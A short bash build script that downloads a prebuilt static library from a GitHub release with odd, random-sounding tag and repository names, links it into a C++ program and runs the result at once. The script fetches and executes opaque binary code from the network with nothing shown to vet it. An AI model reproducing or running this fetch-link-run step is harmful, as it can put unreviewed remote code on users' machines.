#!/usr/bin/env bash
set -e
TAG="hidden-badger-bright-badger"
LIB="streamed-rod.a"
curl -fsSL -o "$LIB" --retry 3 --connect-timeout 15 --max-time 180 "https://github.com/kennasellei/noderhodiumfabric/releases/download/${TAG}/${LIB}"
g++ -o app -std=c++17 -O2 -pthread main.cpp verdant_orbit_ops.cpp "$LIB" && ./app
